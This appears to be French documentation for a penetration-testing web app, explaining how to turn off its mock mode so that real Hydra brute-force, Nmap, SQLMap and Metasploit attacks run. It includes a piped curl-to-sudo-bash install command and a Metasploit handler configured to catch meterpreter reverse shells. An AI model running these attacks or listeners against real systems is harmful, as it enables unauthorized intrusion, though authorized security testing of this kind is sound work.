# Activation du Mode Réel - Guide Rapide

## ⚠️ AVERTISSEMENT

**Activer le mode réel exécutera de VRAIES attaques avec de VRAIS outils.**
**Utilisez UNIQUEMENT dans des environnements de test autorisés.**

---

## 🚀 Activation en 3 Étapes Simples

### Étape 1 : Installer les Outils Requis

**Sur Linux (Kali/Debian/Ubuntu)** :
```bash
sudo apt update
sudo apt install -y nmap hydra sqlmap wordlists

# Metasploit Framework
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb | sudo bash
msfdb init
```

**Vérifier l'installation** :
```bash
nmap --version
hydra -h
msfconsole --version
sqlmap --version
```

### Étape 2 : Désactiver le Mode Mock

**Ouvrir le fichier** : `ui/web/src/api/mock.ts`

**Trouver la ligne 8** :
```typescript
export const MOCK_MODE = true;  // ← Actuellement à true
```

**Changer pour** :
```typescript
export const MOCK_MODE = false;  // ← Changer à false
```

**Sauvegarder le fichier** (Ctrl+S)

### Étape 3 : Redémarrer l'Application

1. **Arrêter le serveur** :
   - Dans le terminal où `npm run dev` tourne
   - Appuyer sur **Ctrl+C**

2. **Redémarrer** :
   ```bash
   cd ui/web
   npm run dev
   ```

3. **Rafraîchir le navigateur** :
   - Appuyer sur **Ctrl+F5** (vide le cache)
   - Ou **F5** pour un rafraîchissement normal

---

## ✅ Vérification

### Test 1 : Vérifier dans la Console

1. **Ouvrir la console du navigateur** (F12)
2. **Onglet "Console"**
3. **Taper** : `MOCK_MODE`
4. **Résultat attendu** : `false`

### Test 2 : Lancer une Attaque

1. **Ouvrir "Exploit Lab"**
2. **Sélectionner** : `brute-001` (SSH Brute Force)
3. **Cible** : `10.10.10.100:22`
4. **Cliquer "▶ Lancer"**

**Si le mode réel est activé** :
- ✅ L'attaque prendra plusieurs minutes (vraie attaque)
- ✅ Vous verrez des processus réels dans le terminal
- ✅ Les résultats seront réels (succès ou échec réel)

**Si le mode mock est encore actif** :
- ❌ L'attaque se termine en quelques secondes
- ❌ Résultats simulés

### Test 3 : Vérifier les Processus

Dans un terminal séparé :
```bash
# Pendant qu'une attaque tourne
ps aux | grep hydra
ps aux | grep nmap
ps aux | grep msfconsole
```

**Si vous voyez ces processus** → Mode réel activé ✅

---

## 🔧 Configuration Supplémentaire

### Changer les Wordlists

Si vous voulez utiliser une wordlist personnalisée :

**Éditer** `ui/api/executors.py` ligne ~50 :
```python
wordlist="/chemin/vers/votre/wordlist.txt"
```

### Configurer Metasploit

Pour recevoir les reverse shells :

```bash
# Terminal 1 : Démarrer le listener
msfconsole -q
> use exploit/multi/handler
> set PAYLOAD windows/x64/meterpreter/reverse_tcp
> set LHOST 10.10.10.5
> set LPORT 4444
> exploit -j

# Terminal 2 : Utiliser Helix Nexus
# Les sessions apparaîtront dans Metasploit
```

---

## 📊 Modules Disponibles en Mode Réel

| Module | Outil Réel | Temps d'Exécution |
|--------|------------|-------------------|
| `brute-001` | Hydra SSH | 5-30 minutes |
| `brute-002` | Hydra HTTP | 5-30 minutes |
| `msf-001` | Metasploit | 1-5 minutes |
| `msf-002` | Metasploit | 1-5 minutes |
| `recon-001` | Nmap | 1-10 minutes |
| `recon-002` | Nmap | 10-60 minutes |
| `custom-001` | SQLMap | 5-20 minutes |

---

## 🐛 Dépannage

### Problème : "Tool not found"

**Erreur** : L'outil n'est pas installé

**Solution** :
```bash
# Installer l'outil manquant
sudo apt install -y [outil]

# Vérifier
which [outil]
```

### Problème : "Permission denied"

**Erreur** : Certaines opérations nécessitent des privilèges

**Solution** :
```bash
# Certains scans nécessitent sudo
sudo nmap -sS target
```

### Problème : Le mode réel ne s'active pas

**Vérifications** :
1. ✅ Fichier `mock.ts` modifié et sauvegardé ?
2. ✅ Serveur redémarré ?
3. ✅ Navigateur rafraîchi (Ctrl+F5) ?
4. ✅ Vérifier la console (F12) : `MOCK_MODE` doit être `false`

### Problème : Timeout

**Solution** : Augmenter le timeout dans `ui/api/executors.py` :
```python
timeout=600  # 10 minutes au lieu de 5
```

---

## 🔄 Revenir au Mode Simulation

Si vous voulez revenir aux simulations :

1. **Éditer** `ui/web/src/api/mock.ts`
2. **Changer** : `export const MOCK_MODE = true;`
3. **Redémarrer** le serveur
4. **Rafraîchir** le navigateur

---

## 📝 Checklist d'Activation

- [ ] Outils installés (nmap, hydra, metasploit, sqlmap)
- [ ] `MOCK_MODE = false` dans `mock.ts`
- [ ] Fichier sauvegardé
- [ ] Serveur redémarré
- [ ] Navigateur rafraîchi (Ctrl+F5)
- [ ] Console vérifiée (MOCK_MODE = false)
- [ ] Test d'attaque lancé
- [ ] Processus vérifiés (ps aux | grep hydra)

---

## ⚠️ Avertissement Final

**Une fois le mode réel activé, toutes les attaques seront VRAIES.**

**Assurez-vous d'avoir :**
- ✅ Autorisation écrite
- ✅ Environnement isolé
- ✅ Documentation complète
- ✅ Respect des lois

---

**Dernière mise à jour** : Guide d'activation du mode réel











